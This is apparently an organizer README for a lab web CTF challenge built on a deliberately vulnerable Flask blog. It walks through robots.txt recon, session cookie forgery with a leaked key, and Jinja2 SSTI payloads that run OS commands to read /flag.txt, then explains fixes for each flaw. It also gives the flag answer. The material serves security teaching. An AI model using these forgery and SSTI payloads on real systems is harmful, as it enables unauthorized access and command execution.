# ⛩ zenki's world — CTF Challenge

> **Difficulty:** Medium / Hard  
> **Category:** Web  
> **Flag:** `H4Perps{welcome_to_zenkis_world}`  
> **Vulnerability chain:** Recon → Session Forgery → SSTI → File Read

---

## 📖 Challenge Story

*"In the space between realms, a world-builder named Zenki constructed a digital sanctuary.
A blog, a lore archive, a personal realm sealed from outsiders.
But Zenki was careless — a developer first, a security practitioner never.
Somewhere in the maze of routes and cookies lies a path to the world's deepest secret.*

*Find the flag. Claim this realm."*

---

## 🎯 Challenge Concept

Players visit a polished anime-style Flask web app — a personal blog and lore-building site.
The app appears simple, but beneath the surface:

1. **Discovery**: `robots.txt` reveals hidden routes including `/dev-notes` and `/backup.zip`
2. **Intel**: `/dev-notes` and `/backup.zip` expose the Flask `SECRET_KEY` and session format
3. **Session Forgery**: Forge a signed Flask session cookie with `role=admin`
4. **SSTI**: Admin "Lore Preview Engine" uses `render_template_string()` on user input
5. **Flag**: Read `/flag.txt` via SSTI payload

---

## 🗺 Intended Player Flow

```
[1] Visit site → inspect robots.txt
        ↓
[2] Discover /dev-notes and /backup.zip
        ↓
[3] Read /dev-notes — SECRET_KEY leaked, session format revealed
    Download /backup.zip — same + forge command + SSTI warning mentioned
        ↓
[4] Forge Flask session cookie:
    {"username": "hacker", "role": "admin"}
    signed with key: zenkiw0rld_s3cr3t
        ↓
[5] Replace browser session cookie → access /admin panel
        ↓
[6] Navigate to /admin/preview (Lore Preview Engine)
        ↓
[7] Enter SSTI payload to read /flag.txt
        ↓
[8] Retrieve flag: H4Perps{welcome_to_zenkis_world}
```

---

## 📁 File / Folder Structure

```
zenkis-world/
├── Dockerfile
├── docker-compose.yml
├── entrypoint.sh
├── requirements.txt
├── README.md               ← this file (organizer only)
└── app/
    ├── app.py              ← main Flask app (all vulnerabilities here)
    ├── init_db.py          ← database seeding
    ├── data/               ← SQLite DB (created at runtime)
    │   └── zenki.db
    ├── static/
    │   └── backup.zip      ← leaked backup (discoverable artifact)
    └── templates/
        ├── base.html
        ├── index.html
        ├── blog.html
        ├── post.html
        ├── lore.html
        ├── lore_hidden.html
        ├── login.html
        ├── register.html
        ├── restricted.html
        ├── admin.html
        ├── admin_preview.html
        ├── admin_flag_hint.html
        └── error.html
```

---

## 🐳 Setup Instructions

### Prerequisites
- Docker + Docker Compose installed

### Steps

```bash
# 1. Clone or extract the challenge directory
cd zenkis-world

# 2. Build and start
docker compose up --build

# 3. Visit the challenge
open http://localhost:5000

# 4. Stop when done
docker compose down
```

The flag is placed at `/flag.txt` inside the container during the Docker build.
No internet connection is required after `docker compose up --build` completes.

---

## 🔓 Full Official Solve Walkthrough

### Step 1 — Reconnaissance

Start with standard web recon. Check `robots.txt`:

```
GET http://localhost:5000/robots.txt
```

Response:
```
User-agent: *
Disallow: /admin
Disallow: /dev-notes
Disallow: /backup.zip
Disallow: /lore/hidden

# zenki told me to hide these. good luck :)
```

Two interesting paths: `/dev-notes` and `/backup.zip`.

---

### Step 2 — Intelligence Gathering

**Visit `/dev-notes`:**

```
GET http://localhost:5000/dev-notes
```

This reveals:
- `SECRET_KEY = "zenkiw0rld_s3cr3t"`
- Session cookie stores `{username, role}`
- `role = "admin"` grants admin access
- `/admin/preview` uses `render_template_string` (SSTI risk mentioned)

**Download `/backup.zip`:**

```
GET http://localhost:5000/backup.zip
```

Unzip it:
```bash
unzip backup.zip
cat backup_readme.txt
```

Contains:
- Confirmed `SECRET_KEY`
- A ready-to-use Python command to forge a session
- Explicit mention of SSTI vulnerability in `/admin/preview`
- Flag location: `/flag.txt`

---

### Step 3 — Session Forgery

Flask session cookies are signed with `itsdangerous`. With the known `SECRET_KEY`, forge an admin session:

```bash
python3 -c "
from flask.sessions import SecureCookieSessionInterface
from flask import Flask
app = Flask(__name__)
app.secret_key = 'zenkiw0rld_s3cr3t'
s = app.session_interface.get_signing_serializer(app)
print(s.dumps({'username': 'hacker', 'role': 'admin'}))
"
```

This prints a signed cookie value like:
```
eyJ1c2VybmFtZSI6ImhhY2tlciIsInJvbGUiOiJhZG1pbiJ9.XXXXX.YYYYYYYYYY
```

**Set the cookie in your browser:**

Open DevTools → Application → Cookies → `http://localhost:5000`  
Set `session` = the forged value.

Or use curl:
```bash
COOKIE=$(python3 -c "
from flask.sessions import SecureCookieSessionInterface
from flask import Flask
app = Flask(__name__)
app.secret_key = 'zenkiw0rld_s3cr3t'
s = app.session_interface.get_signing_serializer(app)
print(s.dumps({'username': 'hacker', 'role': 'admin'}))
")

curl -s -b "session=$COOKIE" http://localhost:5000/admin | grep -i "sanctum\|admin"
```

---

### Step 4 — Confirm Admin Access

Visit `http://localhost:5000/admin` with the forged cookie.  
You should see the **Admin Sanctum** page with user list and navigation to the preview engine.

Optionally visit `/lore/hidden` for additional lore flavor/hints.

---

### Step 5 — SSTI Exploitation

Navigate to `http://localhost:5000/admin/preview`.

This is a textarea that accepts raw Jinja2 template content and renders it with `render_template_string()`.

**Test for SSTI:**
```
{{ 7 * 7 }}
```
Output: `49` — confirmed SSTI.

**Read `/flag.txt`:**

```
{{ ''.__class__.__mro__[1].__subclasses__() }}
```

Find index of `_io.FileIO` or use the simpler file-read approach:

```jinja2
{{ lipsum.__globals__['os'].popen('cat /flag.txt').read() }}
```

Or the classic MRO chain:

```jinja2
{% for c in ''.__class__.__mro__[1].__subclasses__() %}
  {% if c.__name__ == 'Popen' %}
    {{ c(['cat','/flag.txt'], stdout=-1).communicate() }}
  {% endif %}
{% endfor %}
```

Or direct file read via `open()`:

```jinja2
{{ (lipsum|attr('\x5f\x5fglobals\x5f\x5f'))['os'].open('/flag.txt',0)|attr('read')(128) }}
```

Simplest working payload:
```jinja2
{{ lipsum.__globals__.os.popen('cat /flag.txt').read() }}
```

---

### Step 6 — Capture the Flag

Output in the "Rendered Output" panel:
```
H4Perps{welcome_to_zenkis_world}
```

---

## 💉 Example Exploit Payloads

### Session Forgery (Python)
```python
from flask.sessions import SecureCookieSessionInterface
from flask import Flask
app = Flask(__name__)
app.secret_key = "zenkiw0rld_s3cr3t"
s = app.session_interface.get_signing_serializer(app)
cookie = s.dumps({"username": "hacker", "role": "admin"})
print(cookie)
```

### Session Forgery (flask-unsign, if installed)
```bash
pip install flask-unsign
flask-unsign --sign --cookie "{'username': 'hacker', 'role': 'admin'}" \
             --secret 'zenkiw0rld_s3cr3t'
```

### SSTI Payloads (escalating)

```jinja2
# Level 1: Confirm injection
{{ 7 * 7 }}

# Level 2: Access globals
{{ config }}

# Level 3: OS access via lipsum
{{ lipsum.__globals__.os.popen('id').read() }}

# Level 4: Read flag
{{ lipsum.__globals__.os.popen('cat /flag.txt').read() }}

# Level 5: Alternative MRO chain
{% set s = ''.__class__.__mro__[1].__subclasses__() %}
{% for c in s %}{% if 'popen' in c.__name__.lower() %}{{ c('cat /flag.txt',shell=True,stdout=-1).communicate()[0] }}{% endif %}{% endfor %}
```

### Full curl one-liner (after generating cookie)
```bash
COOKIE=$(python3 -c "from flask.sessions import SecureCookieSessionInterface; from flask import Flask; app=Flask(__name__); app.secret_key='zenkiw0rld_s3cr3t'; s=app.session_interface.get_signing_serializer(app); print(s.dumps({'username':'hacker','role':'admin'}))")

curl -s -X POST http://localhost:5000/admin/preview \
  -b "session=$COOKIE" \
  -d "lore_content={{ lipsum.__globals__.os.popen('cat /flag.txt').read() }}"
```

---

## 💡 Hints (3 Levels)

### Level 1 — Vague
> *"Zenki was a storyteller, not a security engineer. She left notes for herself — and for those who knew where to look. Every well-built world has a map."*

### Level 2 — Useful
> *"Web servers speak their secrets to those who ask politely. Check what the server tells search engines not to index. Once you have the key, remember that Flask sessions are not opaque — they are signed, not encrypted. The admin panel has a feature that renders things it shouldn't."*

### Level 3 — Nearly Explicit
> *"1) Read `robots.txt` and visit the paths it tries to hide.  
> 2) The `SECRET_KEY` in `/dev-notes` lets you forge a Flask session cookie — set `role=admin`.  
> 3) In `/admin/preview`, the textarea passes your input to `render_template_string()`. Try `{{ 7*7 }}` first, then escalate to `{{ lipsum.__globals__.os.popen('cat /flag.txt').read() }}`."*

---

## 🛡 Security Notes (for organizers/education)

### Vulnerability 1 — Information Disclosure via robots.txt / exposed routes

**Why it exists:** `robots.txt` is used to tell search engine crawlers which paths to skip — but it is publicly readable and effectively a roadmap for attackers. Exposing internal route names (`/dev-notes`, `/backup.zip`) here defeats the purpose.

**Real fix:**
- Never list sensitive internal routes in `robots.txt`
- Remove development artifacts (`/dev-notes`, `/backup.zip`) before any deployment
- Use authentication, not obscurity, to protect sensitive endpoints

---

### Vulnerability 2 — Hardcoded / leaked SECRET_KEY

**Why it exists:** The Flask `SECRET_KEY` is hardcoded in source and further leaked via exposed dev files. This allows anyone to forge valid signed session cookies.

**Real fix:**
```python
# In a real app:
import os
app.secret_key = os.environ["SECRET_KEY"]  # Set via .env or secrets manager
```
Never commit secrets to source code. Use environment variables, HashiCorp Vault, AWS Secrets Manager, etc.

---

### Vulnerability 3 — Client-controlled role in session (broken access control)

**Why it exists:** The session cookie stores `role=admin|user` and the app trusts this value directly for authorization. Since the cookie can be forged (due to the leaked key), this is trivially bypassed.

**Real fix:** Never store authorization roles in client-side sessions. Store only a user ID, and look up the role server-side from the database on each request:

```python
def admin_required(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        user_id = session.get("user_id")
        if not user_id:
            abort(403)
        user = db.get_user(user_id)
        if user.role != "admin":
            abort(403)
        return f(*args, **kwargs)
    return decorated
```

---

### Vulnerability 4 — Server-Side Template Injection (SSTI)

**Why it exists:** `render_template_string(user_input)` is called directly on unsanitized user input in `/admin/preview`. Jinja2 templates have access to Python internals, including the OS, allowing arbitrary command execution.

**Real fix:**
```python
# Option A: Never render user input as templates
# Just HTML-escape and display as text:
from markupsafe import escape
rendered = escape(raw_content)

# Option B: Use Jinja2 SandboxedEnvironment (limited protection)
from jinja2.sandbox import SandboxedEnvironment
env = SandboxedEnvironment()
rendered = env.from_string(raw_content).render()

# Option C: Use a dedicated safe markup language (Markdown, etc.)
import markdown
rendered = markdown.markdown(raw_content)
```

SSTI is a critical vulnerability — in production systems it typically means full server compromise.

---

## 🔖 Flag

```
H4Perps{welcome_to_zenkis_world}
```

Location in container: `/flag.txt`  
Accessible via: SSTI in `/admin/preview` (after session forgery)

---

*Challenge designed for local/lab CTF use only. Do not deploy to internet-facing infrastructure.*
